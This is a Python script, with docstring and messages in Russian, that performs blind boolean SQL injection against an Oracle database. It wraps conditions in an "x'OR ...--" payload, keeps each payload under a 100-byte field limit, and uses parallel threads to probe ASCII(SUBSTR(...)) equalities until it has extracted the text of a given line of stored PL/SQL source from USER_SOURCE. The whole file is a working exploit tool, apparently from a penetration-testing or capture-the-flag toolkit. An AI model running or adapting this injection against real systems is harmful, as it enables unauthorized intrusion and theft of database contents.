"""Чтение строки исходника целиком.

Адрес строки по номеру и токену:
    (SELECT TEXT FROM USER_SOURCE WHERE LINE=610 AND INSTR(TEXT,'REES')!=0)
— 69 знаков; токен должен быть уникален внутри строки, тогда скаляр
возвращает ровно одну строку. Вместе с проверкой знака

    ASCII(SUBSTR(<адрес>,p,1))=код

условие помещается в лимит поля (98 B из 100).

Знак определяется равенством по списку правдоподобных символов: для
PL/SQL это около 90 проб на знак, читаются они параллельно.

    python3 src_line.py 610 REES
"""
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fast import truth  # noqa: E402

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100

CANDIDATES = (
    [32] + list(range(65, 91)) + list(range(97, 123)) + list(range(48, 58)) +
    [40, 41, 44, 46, 39, 58, 59, 61, 43, 45, 42, 47, 37, 60, 62, 33, 35, 38, 94, 124, 10, 9]
)


def payload_len(cond):
    return len(PREFIX + cond + SUFFIX)


def check(cond):
    if payload_len(cond) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B): %s' % (payload_len(cond), cond))
    return truth(cond, anchored=False)


def addr(line, token):
    return "(SELECT TEXT FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (line, token)


def read_text(base, maxlen=260, workers=20):
    """Текст по адресу: посимвольные пробы равенством, параллельно."""

    def char_at(pos):
        def one(code):
            cond = "ASCII(SUBSTR(%s,%d,1))=%d" % (base, pos, code)
            if payload_len(cond) > LIMIT:
                return None, False
            try:
                return code, check(cond)
            except Exception:  # noqa: BLE001
                return code, False

        with ThreadPoolExecutor(max_workers=workers) as pool:
            for code, ok in pool.map(one, CANDIDATES):
                if ok:
                    return chr(code)
        return ''

    chars = []
    for pos in range(1, maxlen + 1):
        ch = char_at(pos)
        chars.append(ch)
        if ch == '':
            break
    return ''.join(chars).rstrip()


def main():
    line = int(sys.argv[1])
    token = sys.argv[2]
    base = addr(line, token)
    if not check("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (line, token)):
        print('строка %d: токен %r не найден' % (line, token))
        return
    print('строка %d, адрес %d B' % (line, len(base)), flush=True)
    print(read_text(base))


if __name__ == '__main__':
    main()
